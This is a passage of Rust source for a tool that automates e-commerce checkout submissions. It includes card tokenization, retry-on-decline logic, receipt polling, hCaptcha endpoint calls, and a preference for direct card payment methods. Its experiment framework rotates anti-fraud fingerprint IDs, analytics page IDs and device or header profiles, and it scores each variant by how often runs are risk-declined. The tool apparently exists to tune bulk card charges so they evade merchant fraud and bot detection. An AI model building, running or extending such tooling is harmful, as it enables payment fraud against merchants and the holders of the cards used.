    /// ap.py-aligned full-query submit with minimal recovery loop (max 3 total
    /// attempts, fresh attempt token every attempt, no sleeps). Recovery only
    /// updates captured fields and retries the submit request; baseline methods
    /// above are untouched.
    pub async fn submit_for_completion_ap_flow_with_recovery(
        &mut self,
    ) -> Result<SubmitRecoveryReport> {
        let mut transport = SessionSubmitRecoveryTransport::new(self);
        drive_submit_recovery(&mut transport, MAX_SUBMIT_RECOVERY_ATTEMPTS).await
    }

    pub async fn poll_for_receipt(&mut self) -> Result<CapturedResponse> {
        let (url, headers, body) = poll_request_parts(&self.ctx)?;
        let response = self
            .send_with_redirects(Method::POST, Url::parse(&url)?, headers, Some(body))
            .await?;
        match response.json() {
            Ok(json) => {
                self.capture_poll_json(&json);
                Ok(response)
            }
            Err(_) => {
                self.captured.poll_receipt_type = None;
                self.captured.processing_error_code = None;
                self.captured.poll_error_type = None;
                self.captured.action_type = None;
                self.captured.action_offer_type = None;
                self.captured.action_challenge_type = None;
                self.captured.poll_graphql_error_code = Some("invalid_json".to_string());
                self.captured.has_offsite_payment_method = None;
                self.captured.recovery_action = Value::Null;
                self.captured.captcha_required = false;
                Err(redirect_error("poll response was not valid JSON"))
            }
        }
    }

    /// Poll up to `max_attempts` times (capped at [`MAX_POLL_ATTEMPTS`]),
    /// sleeping via the injected async sleep function using the clamped
    /// `pollDelay`. Stops on terminal receipt, `CAPTCHA_REQUIRED`, or attempt
    /// budget exhaustion.
    pub async fn poll_for_receipt_until_terminal<F, Fut>(
        &mut self,
        max_attempts: usize,
        mut sleep_fn: F,
    ) -> Result<PollDecision>
    where
        F: FnMut(u64) -> Fut,
        Fut: std::future::Future<Output = ()>,
    {
        let effective_max = max_attempts.min(MAX_POLL_ATTEMPTS);
        if effective_max == 0 {
            return Ok(PollDecision::MaxAttempts);
        }
        for attempt in 0..effective_max {
            self.poll_for_receipt().await?;
            let plan = plan_poll(&self.captured, attempt + 1, effective_max);
            if plan.decision != PollDecision::Continue {
                return Ok(plan.decision);
            }
            if attempt + 1 >= effective_max {
                return Ok(PollDecision::MaxAttempts);
            }
            sleep_fn(plan.delay_ms).await;
        }
        Ok(PollDecision::MaxAttempts)
    }

    pub async fn atlas_address_predictions(&mut self) -> Result<CapturedResponse> {
        let (url, headers, body) = atlas_request_parts(&self.ctx)?;
        self.send_with_redirects(Method::POST, Url::parse(&url)?, headers, Some(body))
            .await
    }

    pub async fn hcaptcha_api_js(&mut self) -> Result<CapturedResponse> {
        let (url, headers) = hcaptcha_api_request_parts(&self.ctx)?;
        self.send_with_redirects(Method::GET, Url::parse(&url)?, headers, None)
            .await
    }

    pub async fn hcaptcha_checksiteconfig(&mut self) -> Result<CapturedResponse> {
        let (url, headers, body) = hcaptcha_checksiteconfig_request_parts(&self.ctx)?;
        self.send_with_redirects(Method::POST, Url::parse(&url)?, headers, Some(body))
            .await
    }

    pub async fn prelude_signals_placeholder(&mut self) -> Result<CapturedResponse> {
        let (url, headers, body) = prelude_request_parts(&self.ctx)?;
        self.send_with_redirects(Method::POST, Url::parse(&url)?, headers, Some(body))
            .await
    }
}

fn ap_proposal_result_typename(value: &Value) -> Option<String> {
    let root = value.get("data").unwrap_or(value);
    let negotiate = root
        .get("session")
        .and_then(|session| session.get("negotiate"))
        .or_else(|| find_json_value(root, "negotiate"));
    negotiate
        .and_then(|negotiate| negotiate.get("result"))
        .or_else(|| find_json_value(root, "result"))
        .and_then(|result| result.get("__typename"))
        .and_then(json_as_string)
}

struct SessionSubmitRecoveryTransport<'a> {
    session: &'a mut DynamicSession,
    pending_repropose_delivery: bool,
    pending_retokenize: bool,
}

impl SessionSubmitRecoveryTransport<'_> {
    fn new(session: &mut DynamicSession) -> SessionSubmitRecoveryTransport<'_> {
        SessionSubmitRecoveryTransport {
            session,
            pending_repropose_delivery: false,
            pending_retokenize: false,
        }
    }
}

impl SubmitRecoveryTransport for SessionSubmitRecoveryTransport<'_> {
    fn fresh_attempt_token(&mut self) -> String {
        self.session.generate_attempt_token()
    }

    fn submit_attempt<'a>(
        &'a mut self,
    ) -> std::pin::Pin<Box<dyn std::future::Future<Output = Result<Value>> + Send + 'a>> {
        Box::pin(async move {
            if self.pending_repropose_delivery {
                self.pending_repropose_delivery = false;
                clear_stale_delivery_state(&mut self.session.ctx);
                match self.session.run_ap_proposal_flow().await {
                    Ok(report) => {
                        if let Some(reason) =
                            ap_proposal_flow_block_reason(&report, &self.session.ctx)
                        {
                            return Err(invalid_input_error(format!(
                                "repropose delivery failed: {reason}"
                            )));
                        }
                    }
                    Err(err) => return Err(err),
                }
            }
            if self.pending_retokenize {
                self.pending_retokenize = false;
                if let Some(card) = self.session.last_card.clone() {
                    let _ = self.session.pci_sessions_tokenize(&card).await;
                }
            }
            let (url, headers, body) = submit_ap_flow_request_parts(&self.session.ctx)?;
            let response = self
                .session
                .send_with_redirects(Method::POST, Url::parse(&url)?, headers, Some(body))
                .await?;
            let json = response.json()?;
            self.session.capture_submit_json(&json);
            Ok(json)
        })
    }

    fn apply_submit_recovery(&mut self, action: SubmitRecoveryAction, response: &Value) {
        self.session.apply_submit_recovery(action, response);
        match action {
            SubmitRecoveryAction::ReproposeDelivery => self.pending_repropose_delivery = true,
            SubmitRecoveryAction::RetokenizeCard => self.pending_retokenize = true,
            _ => {}
        }
    }
}

// ---------------------------------------------------------------------------
// Dynamic helpers: attempt tokens, HTML extraction, JSON navigation
// ---------------------------------------------------------------------------

static ATTEMPT_TOKEN_COUNTER: AtomicU64 = AtomicU64::new(0x9E37_79B9_7F4A_7C15);

/// Deterministic attempt-token builder: `<prefix>-<10 lowercase alphanumeric>`.
pub fn make_attempt_token(prefix: &str, seed: u64) -> String {
    const ALPHABET: &[u8; 36] = b"0123456789abcdefghijklmnopqrstuvwxyz";
    let prefix = prefix.trim();
    let prefix = if prefix.is_empty() {
        "checkout"
    } else {
        prefix
    };
    let mut state = seed;
    let mut suffix = String::with_capacity(ATTEMPT_TOKEN_SUFFIX_LEN);
    for _ in 0..ATTEMPT_TOKEN_SUFFIX_LEN {
        state = state.wrapping_add(0x9E37_79B9_7F4A_7C15);
        let mut z = state;
        z = (z ^ (z >> 30)).wrapping_mul(0xBF58_476D_1CE4_E5B9);
        z = (z ^ (z >> 27)).wrapping_mul(0x94D0_49BB_1331_11EB);
        z ^= z >> 31;
        suffix.push(ALPHABET[(z % 36) as usize] as char);
    }
    format!("{}-{}", prefix, suffix)
}

/// Pick the attempt-token prefix from captured checkout id/token.
pub fn attempt_token_prefix(ctx: &FlowContext) -> String {
    if !is_placeholder_value(&ctx.checkout_id) {
        ctx.checkout_id.clone()
    } else if !is_placeholder_value(&ctx.checkout_token_param) {
        ctx.checkout_token_param.clone()
    } else {
        "checkout".to_string()
    }
}

fn next_attempt_seed() -> u64 {
    let nanos = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|duration| duration.as_nanos() as u64)
        .unwrap_or(0);
    let counter = ATTEMPT_TOKEN_COUNTER.fetch_add(0x9E37_79B9_7F4A_7C15, Ordering::Relaxed);
    let pid = std::process::id() as u64;
    let stack_marker = &counter as *const u64 as u64;
    nanos ^ counter.rotate_left(17) ^ (pid << 32) ^ stack_marker.rotate_left(9)
}

fn is_placeholder_value(value: &str) -> bool {
    let trimmed = value.trim();
    trimmed.is_empty()
        || (trimmed.starts_with('<') && trimmed.ends_with('>'))
        || trimmed.contains("REDACTED")
}

fn header_value<'a>(headers: &'a HeaderMap, name: &str) -> Option<&'a str> {
    headers
        .get(name)
        .and_then(|value| value.to_str().ok())
        .map(str::trim)
        .filter(|value| !value.is_empty())
}

fn same_origin(a: &Url, b: &Url) -> bool {
    let hosts_match = match (a.host_str(), b.host_str()) {
        (Some(left), Some(right)) => left.eq_ignore_ascii_case(right),
        _ => false,
    };
    a.scheme().eq_ignore_ascii_case(b.scheme())
        && hosts_match
        && a.port_or_known_default() == b.port_or_known_default()
}

fn strip_cross_origin_headers(headers: &mut HeaderMap) {
    for name in [
        "cookie",
        "authorization",
        "proxy-authorization",
        "x-checkout-one-session-token",
        "shopify-identification-signature",
        "x-checkout-cardsink-caller-identification-signature",
        "x-checkout-web-source-id",
        "shopify-checkout-source",
        "origin",
        "referer",
    ] {
        let _ = headers.remove(name);
    }
}

fn redirect_error(message: impl Into<String>) -> Box<dyn std::error::Error + Send + Sync> {
    Box::new(std::io::Error::new(
        std::io::ErrorKind::InvalidData,
        message.into(),
    ))
}

fn redact_str(value: &str) -> &'static str {
    if value.is_empty() {
        ""
    } else {
        "<redacted>"
    }
}

fn redact_option(value: &Option<String>) -> Option<&'static str> {
    value.as_ref().map(|_| "<redacted>")
}

fn redacted_url(url: &Url) -> String {
    let host = url.host_str().unwrap_or("<host>");
    format!("{}://{}", url.scheme(), host)
}

fn decode_html_entities(input: &str) -> String {
    let mut output = input
        .replace("&quot;", "\"")
        .replace("&#34;", "\"")
        .replace("&#x22;", "\"")
        .replace("&#X22;", "\"")
        .replace("&apos;", "'")
        .replace("&#39;", "'")
        .replace("&lt;", "<")
        .replace("&gt;", ">");
    output = output.replace("&amp;", "&");
    output
}

fn parse_html_attributes(tag: &str) -> Vec<(String, String)> {
    let mut attrs = Vec::new();
    let mut rest = tag.strip_prefix('<').unwrap_or(tag);
    let tag_name_end = rest
        .find(|ch: char| ch.is_whitespace() || ch == '>' || ch == '/')
        .unwrap_or(rest.len());
    rest = &rest[tag_name_end..];
    loop {
        rest = rest.trim_start();
        if rest.is_empty() || rest.starts_with('>') || rest.starts_with("/>") {
            break;
        }
        let name_end = rest
            .find(|ch: char| ch.is_whitespace() || ch == '=' || ch == '>' || ch == '/')
            .unwrap_or(rest.len());
        if name_end == 0 {
            rest = &rest[1..];
            continue;
        }
        let name = rest[..name_end].to_ascii_lowercase();
        rest = rest[name_end..].trim_start();
        let mut value = String::new();
        if let Some(after_eq) = rest.strip_prefix('=') {
            rest = after_eq.trim_start();
            if let Some(first) = rest.chars().next() {
                if first == '"' || first == '\'' {
                    rest = &rest[first.len_utf8()..];
                    if let Some(end) = rest.find(first) {
                        value = rest[..end].to_string();
                        rest = &rest[end + first.len_utf8()..];
                    } else {
                        value = rest.to_string();
                        rest = "";
                    }
                } else {
                    let end = rest
                        .find(|ch: char| ch.is_whitespace() || ch == '>')
                        .unwrap_or(rest.len());
                    value = rest[..end].to_string();
                    rest = &rest[end..];
                }
            }
        }
        attrs.push((name, value));
    }
    attrs
}

fn extract_meta_content(text: &str, names: &[&str]) -> Option<String> {
    let lower = text.to_ascii_lowercase();
    let mut search_from = 0;
    while let Some(relative) = lower[search_from..].find("<meta") {
        let tag_start = search_from + relative;
        let after_name = tag_start + "<meta".len();
        if let Some(next) = text[after_name..].chars().next() {
            if next.is_ascii_alphanumeric() || next == '-' || next == '_' {
                search_from = after_name;
                continue;
            }
        }
        let mut tag_end = None;
        let mut quote: Option<char> = None;
        for (offset, ch) in text[after_name..].char_indices() {
            if let Some(active_quote) = quote {
                if ch == active_quote {
                    quote = None;
                }
            } else if ch == '"' || ch == '\'' {
                quote = Some(ch);
            } else if ch == '>' {
                tag_end = Some(after_name + offset);
                break;
            }
        }
        let Some(tag_end) = tag_end else {
            break;
        };
        let tag = &text[tag_start..=tag_end];
        let mut meta_name: Option<String> = None;
        let mut meta_content: Option<String> = None;
        for (attr_name, raw_value) in parse_html_attributes(tag) {
            if attr_name == "name" {
                meta_name = Some(decode_html_entities(&raw_value).trim().to_string());
            } else if attr_name == "content" {
                meta_content = Some(raw_value);
            }
        }
        if let (Some(name), Some(raw_content)) = (meta_name, meta_content) {
            if names
                .iter()
                .any(|target| target.eq_ignore_ascii_case(&name))
            {
                let decoded = decode_html_entities(&raw_content);
                let cleaned = decoded
                    .trim()
                    .trim_matches(|ch| ch == '"' || ch == '\'')
                    .trim()
                    .to_string();
                if !cleaned.is_empty() {
                    return Some(cleaned);
                }
            }
        }
        search_from = tag_end + 1;
    }
    None
}

fn first_extract(text: &str, keys: &[&str]) -> Option<String> {
    for key in keys {
        if let Some(value) = extract_key_value(text, key) {
            return Some(value);
        }
    }
    None
}

fn first_extract_ci(text: &str, keys: &[&str]) -> Option<String> {
    for key in keys {
        if let Some(value) = extract_key_value_ci(text, key) {
            return Some(value);
        }
    }
    None
}

fn key_boundary_ok(text: &str, index: usize, key: &str) -> bool {
    let Some(key_first) = key.chars().next() else {
        return false;
    };
    if !key_first.is_ascii_alphanumeric() {
        return true;
    }
    let Some(previous) = text[..index].chars().next_back() else {
        return true;
    };
    !(previous.is_ascii_alphanumeric() || previous == '_' || previous == '-')
}

fn extract_key_value(text: &str, key: &str) -> Option<String> {
    extract_key_value_with_end(text, key).map(|(value, _)| value)
}

fn parse_key_at(text: &str, key: &str, index: usize) -> Option<(String, usize)> {
    let key_end = index + key.len();
    let raw_rest = text.get(key_end..)?;
    let rest_trimmed = raw_rest.trim_start();
    let mut offset = key_end + (raw_rest.len() - rest_trimmed.len());
    let mut rest = rest_trimmed;
    if let Some(stripped) = rest.strip_prefix('"').or_else(|| rest.strip_prefix('\'')) {
        let candidate = stripped.trim_start();
        if candidate.starts_with(':') || candidate.starts_with('=') {
            offset += rest.len() - candidate.len();
            rest = candidate;
        }
    }
    let separator = rest.chars().next()?;
    if separator != ':' && separator != '=' {
        return None;
    }
    let raw_value = &rest[separator.len_utf8()..];
    let value_part = raw_value.trim_start();
    offset += separator.len_utf8() + (raw_value.len() - value_part.len());
    let (value, consumed) = parse_quoted_or_bare_with_end(value_part)?;
    if value.is_empty() {
        None
    } else {
        Some((value, offset + consumed))
    }
}

fn extract_key_value_with_end(text: &str, key: &str) -> Option<(String, usize)> {
    for (index, _) in text.match_indices(key) {
        if !key_boundary_ok(text, index, key) {
            continue;
        }
        if let Some(found) = parse_key_at(text, key, index) {
            return Some(found);
        }
    }
    None
}

fn extract_key_value_ci(text: &str, key: &str) -> Option<String> {
    let haystack = text.to_ascii_lowercase();
    let needle = key.to_ascii_lowercase();
    for (index, _) in haystack.match_indices(&needle) {
        if !key_boundary_ok(&haystack, index, &needle) {
            continue;
        }
        if let Some((value, _)) = parse_key_at(text, &needle, index) {
            return Some(value);
        }
    }
    None
}

fn parse_quoted_or_bare_with_end(input: &str) -> Option<(String, usize)> {
    let first = input.chars().next()?;
    if first == '"' || first == '\'' {
        let mut output = String::new();
        let mut escaped = false;
        let slice = &input[first.len_utf8()..];
        for (offset, ch) in slice.char_indices() {
            if escaped {
                match ch {
                    'n' => output.push('\n'),
                    'r' => output.push('\r'),
                    't' => output.push('\t'),
                    '"' => output.push('"'),
                    '\'' => output.push('\''),
                    '\\' => output.push('\\'),
                    '/' => output.push('/'),
                    other => {
                        output.push('\\');
                        output.push(other);
                    }
                }
                escaped = false;
            } else if ch == '\\' {
                escaped = true;
            } else if ch == first {
                let consumed = first.len_utf8() + offset + ch.len_utf8();
                return Some((output, consumed));
            } else {
                output.push(ch);
            }
        }
        None
    } else {
        let end = input
            .find(|ch: char| {
                ch.is_whitespace() || matches!(ch, ',' | '}' | ']' | ';' | '&' | '<' | '>')
            })
            .unwrap_or(input.len());
        let value = input[..end].trim().trim_end_matches(',').to_string();
        if value.is_empty() {
            None
        } else {
            Some((value, end))
        }
    }
}

fn normalize_vault_domain(value: &str) -> String {
    let trimmed = value.trim();
    if let Ok(url) = Url::parse(trimmed) {
        url.host_str().unwrap_or(trimmed).to_string()
    } else {
        trimmed.trim_matches('/').to_string()
    }
}

fn extract_vault_domain_near_end(text: &str, end: usize) -> Option<String> {
    if end >= text.len() {
        return None;
    }
    let start = if text.is_char_boundary(end) {
        end
    } else {
        return None;
    };
    let mut limit = end.saturating_add(500).min(text.len());
    while limit > start && !text.is_char_boundary(limit) {
        limit -= 1;
    }
    let window = &text[start..limit];
    let value = extract_key_value(window, "domain")?;
    let domain = normalize_vault_domain(&value);
    if domain.is_empty() {
        None
    } else {
        Some(domain)
    }
}

fn find_card_fields_url(text: &str) -> Option<String> {
    let needle = "card_fields.js";
    for (index, _) in text.match_indices(needle) {
        let end = index + needle.len();
        let start = text[..index]
            .rfind(|ch: char| {
                ch.is_whitespace()
                    || matches!(
                        ch,
                        '"' | '\'' | '<' | '>' | '(' | ')' | '{' | '}' | ',' | ';' | '='
                    )
            })
            .map(|position| position + 1)
            .unwrap_or(0);
        let raw = text[start..end].trim();
        if !raw.contains("/build/") {
            continue;
        }
        let candidate = if let Some(rest) = raw.strip_prefix("//") {
            format!("https://{rest}")
        } else {
            raw.to_string()
        };
        if Url::parse(&candidate).is_ok() || candidate.starts_with("/build/") {
            return Some(candidate);
        }
    }
    None
}

fn find_absolute_url_with_segment(text: &str, segment: &str) -> Option<String> {
    for (index, _) in text.match_indices("http") {
        if index > 0 {
            let previous = text[..index].chars().next_back();
            if matches!(previous, Some(ch) if ch.is_ascii_alphanumeric()) {
                continue;
            }
        }
        let rest = &text[index..];
        let end = rest
            .find(|ch: char| {
                ch.is_whitespace() || matches!(ch, '"' | '\'' | '<' | '>' | ')' | ']' | '}' | ',')
            })
            .unwrap_or(rest.len());
        let candidate = &rest[..end];
        if let Ok(url) = Url::parse(candidate) {
            let segments: Vec<&str> = url
                .path_segments()
                .map(|segments| segments.collect())
                .unwrap_or_default();
            if segments.iter().any(|item| *item == segment) {
                return Some(candidate.to_string());
            }
        }
    }
    None
}

fn extract_build_segment_from_text(raw: &str) -> Option<String> {
    let marker = "/build/";
    let index = raw.find(marker)?;
    let rest = &raw[index + marker.len()..];
    let segment = rest
        .split(|ch| matches!(ch, '/' | '?' | '#'))
        .next()?
        .trim();
    if segment.is_empty() {
        None
    } else {
        Some(segment.to_string())
    }
}

fn json_as_string(value: &Value) -> Option<String> {
    if let Some(text) = value.as_str() {
        if !text.is_empty() {
            return Some(text.to_string());
        }
        return None;
    }
    if let Value::Object(map) = value {
        for key in ["token", "value", "id", "sessionToken"] {
            if let Some(text) = map.get(key).and_then(Value::as_str) {
                if !text.is_empty() {
                    return Some(text.to_string());
                }
            }
        }
    }
    None
}

fn json_as_u64(value: &Value) -> Option<u64> {
    if let Some(number) = value.as_u64() {
        return Some(number);
    }
    if let Some(number) = value.as_i64() {
        if number >= 0 {
            return Some(number as u64);
        }
    }
    if let Some(number) = value.as_f64() {
        if number.is_finite() && number >= 0.0 {
            return Some(number as u64);
        }
    }
    value.as_str().and_then(|text| text.trim().parse().ok())
}

fn find_json_value<'a>(value: &'a Value, key: &str) -> Option<&'a Value> {
    match value {
        Value::Object(map) => {
            if let Some(found) = map.get(key) {
                return Some(found);
            }
            for child in map.values() {
                if let Some(found) = find_json_value(child, key) {
                    return Some(found);
                }
            }
            None
        }
        Value::Array(items) => {
            for child in items {
                if let Some(found) = find_json_value(child, key) {
                    return Some(found);
                }
            }
            None
        }
        _ => None,
    }
}

fn find_json_string(value: &Value, key: &str) -> Option<String> {
    find_json_value(value, key).and_then(json_as_string)
}

fn find_json_bool(value: &Value, key: &str) -> Option<bool> {
    find_json_value(value, key).and_then(Value::as_bool)
}

fn find_json_u64(value: &Value, key: &str) -> Option<u64> {
    find_json_value(value, key).and_then(json_as_u64)
}

fn extract_delivery_handle(value: &Value) -> Option<String> {
    match value {
        Value::String(text) if !text.is_empty() => Some(text.clone()),
        Value::Object(map) => map.get("handle").and_then(json_as_string).or_else(|| {
            map.get("deliveryStrategyByHandle")
                .and_then(extract_delivery_handle)
        }),
        _ => None,
    }
}

fn find_delivery_strategy_handle(value: &Value) -> Option<String> {
    // Live checkout-web responses (non-Minky themes) expose
    // `selectedDeliveryStrategy: {"__typename": "...", "handle": "..."}` directly,
    // while the captured Minky shape nests it under `deliveryStrategyByHandle`.
    if let Some(selected) = find_json_value(value, "selectedDeliveryStrategy") {
        if let Some(found) = extract_delivery_handle(selected) {
            return Some(found);
        }
    }
    match value {
        Value::Object(map) => {
            if let Some(found) = map
                .get("deliveryStrategyByHandle")
                .and_then(extract_delivery_handle)
            {
                return Some(found);
            }
            for child in map.values() {
                if let Some(found) = find_delivery_strategy_handle(child) {
                    return Some(found);
                }
            }
            None
        }
        Value::Array(items) => {
            for child in items {
                if let Some(found) = find_delivery_strategy_handle(child) {
                    return Some(found);
                }
            }
            None
        }
        _ => None,
    }
}

fn find_delivery_expectation_signed_handle(value: &Value) -> Option<String> {
    match value {
        Value::Object(map) => {
            if let Some(lines) = map.get("deliveryExpectationLines") {
                if let Some(items) = lines.as_array() {
                    for item in items {
                        if let Some(found) = item.get("signedHandle").and_then(json_as_string) {
                            return Some(found);
                        }
                    }
                } else if let Some(found) = lines.get("signedHandle").and_then(json_as_string) {
                    return Some(found);
                }
            }
            for child in map.values() {
                if let Some(found) = find_delivery_expectation_signed_handle(child) {
                    return Some(found);
                }
            }
            None
        }
        Value::Array(items) => {
            for child in items {
                if let Some(found) = find_delivery_expectation_signed_handle(child) {
                    return Some(found);
                }
            }
            None
        }
        _ => None,
    }
}

fn is_non_card_gateway(name: &str, id: &str, typename: &str) -> bool {
    let haystack = format!("{name} {id} {typename}").to_ascii_lowercase();
    if haystack.contains("wallet") || haystack.contains("giftcard") {
        return true;
    }
    [
        "paypal",
        "google_pay",
        "googlepay",
        "shop_pay",
        "shoppay",
        "shop pay",
        "shopify_installments",
        "klarna",
        "afterpay",
        "afterpay_clearpay",
        "clearpay",
        "sezzle",
        "affirm",
        "zip",
        "laybuy",
        "amazon_pay",
        "amazon pay",
        "apple_pay",
        "applepay",
    ]
    .iter()
    .any(|keyword| haystack.contains(keyword))
}

/// Pure payment-method picker: prefers a direct card method over wallet /
/// buy-now-pay-later gateways (Go `isNonCardGateway` parity), keeping the first
/// non-card candidate as a fallback when no direct card method exists.
pub fn pick_payment_method_identifier(value: &Value) -> Option<String> {
    let seller = ["sellerProposal", "sellerProposals", "sellerProposalPayload"]
        .iter()
        .find_map(|key| find_json_value(value, key).filter(|candidate| !candidate.is_null()))
        .or_else(|| {
            if value.get("sellerProposal").is_some()
                || value.get("payment").is_some()
                || value.get("availablePaymentLines").is_some()
            {
                Some(value)
            } else {
                None
            }
        });

    if let Some(seller) = seller {
        let lines = seller
            .get("payment")
            .and_then(|payment| payment.get("availablePaymentLines"))
            .and_then(Value::as_array)
            .or_else(|| find_json_value(seller, "availablePaymentLines").and_then(Value::as_array));
        if let Some(lines) = lines {
            let mut direct: Option<String> = None;
            let mut fallback: Option<String> = None;
            for line in lines {
                let Some(method) = line.get("paymentMethod").filter(|method| !method.is_null())
                else {
                    continue;
                };
                let Some(identifier) = method
                    .get("paymentMethodIdentifier")
                    .and_then(json_as_string)
                    .map(|text| text.trim().to_string())
                    .filter(|text| !is_placeholder_value(text))
                else {
                    continue;
                };
                let name = method
                    .get("extensibilityDisplayName")
                    .and_then(Value::as_str)
                    .or_else(|| method.get("name").and_then(Value::as_str))
                    .or_else(|| method.get("brand").and_then(Value::as_str))
                    .or_else(|| method.get("displayName").and_then(Value::as_str))
                    .unwrap_or("");
                let typename = method
                    .get("__typename")
                    .and_then(Value::as_str)
                    .unwrap_or("");
                if is_non_card_gateway(name, &identifier, typename) {
                    if fallback.is_none() {
                        fallback = Some(identifier);
                    }
                    continue;
                }
                if direct.is_none() {
                    direct = Some(identifier);
                }
            }
            if let Some(identifier) = direct.or(fallback) {
                return Some(identifier);
            }
        }
    }

    for key in ["sellerProposal", "sellerProposals", "sellerProposalPayload"] {
        if let Some(seller) = find_json_value(value, key) {
            if let Some(found) = find_json_string(seller, "paymentMethodIdentifier")
                .map(|text| text.trim().to_string())
                .filter(|text| !is_placeholder_value(text))
            {
                return Some(found);
            }
        }
    }
    for key in ["paymentMethod", "paymentMethods", "paymentLines", "payment"] {
        if let Some(payment) = find_json_value(value, key) {
            if let Some(found) = find_json_string(payment, "paymentMethodIdentifier")
                .map(|text| text.trim().to_string())
                .filter(|text| !is_placeholder_value(text))
            {
                return Some(found);
            }
        }
    }
    find_json_string(value, "paymentMethodIdentifier")
        .map(|text| text.trim().to_string())
        .filter(|text| !is_placeholder_value(text))
}

fn find_payment_flexibility_terms_id(value: &Value) -> Option<String> {
    for key in ["paymentFlexibilityTermsId", "paymentFlexibilityTermsID"] {
        if let Some(found) = find_json_string(value, key)
            .map(|text| text.trim().to_string())
            .filter(|text| !is_placeholder_value(text))
        {
            return Some(found);
        }
    }
    fn walk(value: &Value) -> Option<String> {
        match value {
            Value::Object(map) => {
                if let Some(template) = map.get("paymentFlexibilityPaymentTermsTemplate") {
                    if let Some(id) = template
                        .get("id")
                        .and_then(json_as_string)
                        .map(|text| text.trim().to_string())
                        .filter(|text| !is_placeholder_value(text))
                    {
                        return Some(id);
                    }
                }
                for child in map.values() {
                    if let Some(found) = walk(child) {
                        return Some(found);
                    }
                }
                None
            }
            Value::Array(items) => items.iter().find_map(walk),
            _ => None,
        }
    }
    walk(value)
}

fn capture_payment_flexibility_terms_id_from_text(text: &str) -> Option<String> {
    let decoded = decode_html_entities(text);
    if let Some(value) = first_extract(
        &decoded,
        &[
            "paymentFlexibilityTermsId",
            "paymentFlexibilityTermsID",
            "paymentFlexibilityPaymentTermsTemplateId",
        ],
    ) {
        let trimmed = value.trim().to_string();
        if !is_placeholder_value(&trimmed) {
            return Some(trimmed);
        }
    }
    for (index, _) in decoded.match_indices("paymentFlexibilityPaymentTermsTemplate") {
        let start = index;
        let mut end = (start + 500).min(decoded.len());
        while end > start && !decoded.is_char_boundary(end) {
            end -= 1;
        }
        if let Some(value) = extract_key_value(&decoded[start..end], "id") {
            let trimmed = value.trim().to_string();
            if !is_placeholder_value(&trimmed) {
                return Some(trimmed);
            }
        }
    }
    None
}

fn find_transformer_fingerprint(value: &Value) -> Option<String> {
    find_json_string(value, "transformerFingerprintV2")
        .map(|text| text.trim().to_string())
        .filter(|text| !is_placeholder_value(text))
}

fn find_checkpoint_data(value: &Value) -> Option<String> {
    find_json_string(value, "checkpointData")
        .map(|text| text.trim().to_string())
        .filter(|text| !is_placeholder_value(text))
}

fn extract_money_amount(value: &Value) -> Option<String> {
    match value {
        Value::String(text) => {
            let trimmed = text.trim();
            if trimmed.is_empty() || is_placeholder_value(trimmed) {
                None
            } else {
                Some(trimmed.to_string())
            }
        }
        Value::Number(number) => Some(number.to_string()),
        Value::Object(map) => map
            .get("value")
            .and_then(extract_money_amount)
            .or_else(|| map.get("amount").and_then(extract_money_amount)),
        _ => None,
    }
}

fn find_available_delivery_strategy_handle(value: &Value) -> Option<String> {
    let strategies = find_json_value(value, "availableDeliveryStrategies")
        .and_then(Value::as_array)
        .or_else(|| {
            find_json_value(value, "deliveryLines")
                .and_then(Value::as_array)
                .and_then(|lines| lines.first())
                .and_then(|line| line.get("availableDeliveryStrategies"))
                .and_then(Value::as_array)
        });
    strategies.and_then(|items| {
        items.iter().find_map(|strategy| {
            strategy
                .get("handle")
                .and_then(Value::as_str)
                .map(str::trim)
                .filter(|handle| !handle.is_empty() && !is_placeholder_value(handle))
                .map(str::to_string)
        })
    })
}

// ---------------------------------------------------------------------------
// Experiment framework: variants, cards, synthetic addresses, run log, scoring
// ---------------------------------------------------------------------------

/// Default log path for experiment runs (append-only JSONL).
pub const DEFAULT_RUN_LOG_PATH: &str = "rust-sh/experiments/runs.jsonl";
/// Control variant id / baseline reference used by scoring.
pub const BASELINE_VARIANT_ID: &str = "baseline";
/// Ideal maximum independent conditions per variant.
pub const MAX_RECOMMENDED_CONDITIONS: usize = 1;
/// Hard cap on stacked conditions; >1 is flagged, >2 is rejected by validation.
pub const HARD_CONDITION_CAP: usize = 2;
/// Minimum variant and baseline runs before a Promote/Reject decision.
pub const MIN_RUNS_FOR_DECISION: usize = 3;
/// Score threshold for Promote.
pub const PROMOTE_THRESHOLD: f64 = 12.0;
/// Score threshold for Reject.
pub const REJECT_THRESHOLD: f64 = -12.0;
/// Confidence smoothing constant (n / (n + k)).
pub const SAMPLE_CONFIDENCE_K: f64 = 4.0;
/// Score penalty per extra independent condition beyond the first.
pub const CONDITION_PENALTY_PER_EXTRA: f64 = 12.0;
/// Score penalty for risk-declined runs (scaled by risk-decline rate).
pub const RISK_DECLINE_PENALTY: f64 = 12.0;

/// Variant kind. Control is baseline only; other kinds map to logical changes.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum VariantKind {
    Control,
    Fingerprint,
    Header,
    Payload,
}

impl VariantKind {
    pub fn as_str(self) -> &'static str {
        match self {
            VariantKind::Control => "control",
            VariantKind::Fingerprint => "fingerprint",
            VariantKind::Header => "header",
            VariantKind::Payload => "payload",
        }
    }
}

/// One logical experiment condition/action.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum TinyChangeAction {
    /// Replace the whole coherent device/header profile (ONE condition, not
    /// one condition per header).
    DeviceProfile(DeviceProfile),
    /// Generate a fresh `_preventify_fingerprint_id` UUID for each run.
    RotateFingerprintId,
    /// Generate a fresh `analytics.pageId` UUID for each run.
    RotateAnalyticsPageId,
    SetIncludeApproximatePostalCode(bool),
    SetMarketingConsentState(MarketingConsentState),
    /// `true` keeps `creditCardBin` (baseline), `false` omits it.
    SetCreditCardBin(bool),
}

/// One declared condition with kind and human description.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct TinyChange {
    pub kind: VariantKind,
    pub description: String,
    pub action: TinyChangeAction,
}

impl TinyChange {
    pub fn device_profile(profile: DeviceProfile, description: impl Into<String>) -> Self {
        Self {
            kind: VariantKind::Header,
            description: description.into(),
            action: TinyChangeAction::DeviceProfile(profile),
        }
    }

    pub fn rotate_fingerprint_id(description: impl Into<String>) -> Self {
        Self {
            kind: VariantKind::Fingerprint,
            description: description.into(),
            action: TinyChangeAction::RotateFingerprintId,
        }
    }

    pub fn rotate_analytics_page_id(description: impl Into<String>) -> Self {
        Self {
            kind: VariantKind::Payload,
            description: description.into(),
            action: TinyChangeAction::RotateAnalyticsPageId,
        }
    }

